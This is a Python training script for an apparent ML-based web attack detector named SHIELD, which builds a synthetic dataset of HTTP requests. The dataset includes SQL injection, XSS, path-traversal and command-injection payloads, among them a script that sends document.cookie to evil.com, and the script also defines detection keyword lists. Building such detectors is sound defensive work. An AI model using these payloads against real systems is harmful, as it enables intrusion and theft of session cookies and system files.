"""
SHIELD — Training Script
Generates synthetic HTTP payload dataset and trains the ML classifier.
Run this once before starting the server: python backend/data/train.py
"""

import os
import pickle
import numpy as np
from sklearn.ensemble import RandomForestClassifier
from sklearn.model_selection import train_test_split
from sklearn.metrics import classification_report
from sklearn.preprocessing import LabelEncoder

# ── Feature extraction ────────────────────────────────────────────────────────

SQLI_KEYWORDS  = ["select", "union", "insert", "drop", "delete", "update",
                   "sleep", "benchmark", "or 1=1", "' or", "xp_", "exec",
                   "--", "/*", "*/", "char(", "0x"]
XSS_KEYWORDS   = ["<script", "javascript:", "onerror=", "onload=", "alert(",
                   "document.cookie", "<img", "svg/onload", "eval(", "src="]
TRAVERSAL      = ["../", "..\\", "%2e%2e", "%2f", "/etc/passwd",
                   "boot.ini", "win.ini", "/proc/"]
CSRF_PATTERNS  = ["csrf", "xsrf", "token=", "referer"]
CMDINJ         = [";ls", "|ls", "&ls", ";cat", "|cat", "&&", "||",
                   ";id", "whoami", "ping -c"]

def extract_features(method: str, url: str, body: str, headers: str) -> list:
    combined = (url + " " + body + " " + headers).lower()
    url_l    = url.lower()
    body_l   = body.lower()

    url_len       = len(url)
    body_len      = len(body)
    special_chars = sum(combined.count(c) for c in ["'", '"', "<", ">", ";",
                                                      "(", ")", "=", "%", "&"])
    sqli_score    = sum(1 for k in SQLI_KEYWORDS  if k in combined)
    xss_score     = sum(1 for k in XSS_KEYWORDS   if k in combined)
    trav_score    = sum(1 for k in TRAVERSAL       if k in combined)
    csrf_score    = sum(1 for k in CSRF_PATTERNS   if k in combined)
    cmd_score     = sum(1 for k in CMDINJ          if k in combined)
    encoded_pct   = combined.count("%")
    hex_patterns  = combined.count("0x")
    is_post       = 1 if method.upper() == "POST" else 0
    param_count   = url.count("=")
    long_param    = 1 if any(len(p) > 50 for p in url.split("&")) else 0

    return [url_len, body_len, special_chars, sqli_score, xss_score,
            trav_score, csrf_score, cmd_score, encoded_pct, hex_patterns,
            is_post, param_count, long_param]

FEATURE_NAMES = ["url_len","body_len","special_chars","sqli_score",
                 "xss_score","trav_score","csrf_score","cmd_score",
                 "encoded_pct","hex_patterns","is_post","param_count",
                 "long_param"]

# ── Synthetic dataset ─────────────────────────────────────────────────────────

def make_dataset():
    samples, labels = [], []

    # NORMAL
    normal = [
        ("GET",  "/index.html", "", "Host: example.com"),
        ("GET",  "/api/users?page=1&limit=10", "", "Accept: application/json"),
        ("POST", "/api/login", "username=admin&password=pass123", "Content-Type: application/x-www-form-urlencoded"),
        ("GET",  "/images/logo.png", "", ""),
        ("GET",  "/about", "", "Referer: /home"),
        ("POST", "/api/search", "query=hello+world", ""),
        ("GET",  "/products?id=5", "", ""),
        ("POST", "/contact", "name=John&email=john@mail.com&msg=Hello", ""),
    ]
    for _ in range(200):
        for m, u, b, h in normal:
            samples.append(extract_features(m, u, b, h))
            labels.append("normal")

    # SQL INJECTION
    sqli = [
        ("GET",  "/api/user?id=1' OR '1'='1", "", ""),
        ("GET",  "/search?q='; DROP TABLE users;--", "", ""),
        ("POST", "/login", "user=admin'--&pass=x", ""),
        ("GET",  "/item?id=1 UNION SELECT username,password FROM users--", "", ""),
        ("GET",  "/page?id=1; SELECT sleep(5)--", "", ""),
        ("GET",  "/api?id=1 AND 1=2 UNION SELECT NULL,table_name FROM information_schema.tables--", "", ""),
    ]
    for _ in range(180):
        for m, u, b, h in sqli:
            samples.append(extract_features(m, u, b, h))
            labels.append("sqli")

    # XSS
    xss = [
        ("GET",  "/search?q=<script>alert('xss')</script>", "", ""),
        ("POST", "/comment", "text=<img src=x onerror=alert(1)>", ""),
        ("GET",  "/page?name=<svg/onload=alert(document.cookie)>", "", ""),
        ("POST", "/profile", "bio=javascript:alert(1)", ""),
        ("GET",  "/api?cb=<script>document.location='http://evil.com/?c='+document.cookie</script>", "", ""),
    ]
    for _ in range(180):
        for m, u, b, h in xss:
            samples.append(extract_features(m, u, b, h))
            labels.append("xss")

    # PATH TRAVERSAL
    traversal = [
        ("GET",  "/download?file=../../../etc/passwd", "", ""),
        ("GET",  "/view?path=..\\..\\windows\\win.ini", "", ""),
        ("GET",  "/file?name=%2e%2e%2f%2e%2e%2fetc%2fpasswd", "", ""),
        ("GET",  "/api/file?f=../../proc/self/environ", "", ""),
        ("GET",  "/read?doc=../../../boot.ini", "", ""),
    ]
    for _ in range(180):
        for m, u, b, h in traversal:
            samples.append(extract_features(m, u, b, h))
            labels.append("path_traversal")

    # COMMAND INJECTION
    cmdinj = [
        ("GET",  "/ping?host=127.0.0.1;ls -la", "", ""),
        ("POST", "/exec", "cmd=cat /etc/passwd", ""),
        ("GET",  "/api?q=hello|whoami", "", ""),
        ("GET",  "/check?ip=127.0.0.1&&id", "", ""),
        ("POST", "/run", "input=test;ping -c 1 evil.com", ""),
    ]
    for _ in range(150):
        for m, u, b, h in cmdinj:
            samples.append(extract_features(m, u, b, h))
            labels.append("cmd_injection")

    return np.array(samples), np.array(labels)

# ── Train & save ──────────────────────────────────────────────────────────────

def train():
    print("[SHIELD] Generating training data...")
    X, y = make_dataset()

    le = LabelEncoder()
    y_enc = le.fit_transform(y)

    X_train, X_test, y_train, y_test = train_test_split(
        X, y_enc, test_size=0.2, random_state=42, stratify=y_enc)

    print("[SHIELD] Training RandomForest classifier...")
    clf = RandomForestClassifier(n_estimators=150, random_state=42, n_jobs=-1)
    clf.fit(X_train, y_train)

    y_pred = clf.predict(X_test)
    print("\n── Classification Report ──")
    print(classification_report(y_test, y_pred, target_names=le.classes_))

    out_dir = os.path.join(os.path.dirname(__file__), "..", "..", "models")
    os.makedirs(out_dir, exist_ok=True)
    model_path = os.path.join(out_dir, "shield_model.pkl")
    with open(model_path, "wb") as f:
        pickle.dump({"clf": clf, "le": le, "features": FEATURE_NAMES}, f)

    print(f"\n[SHIELD] Model saved → {model_path}")

if __name__ == "__main__":
    train()
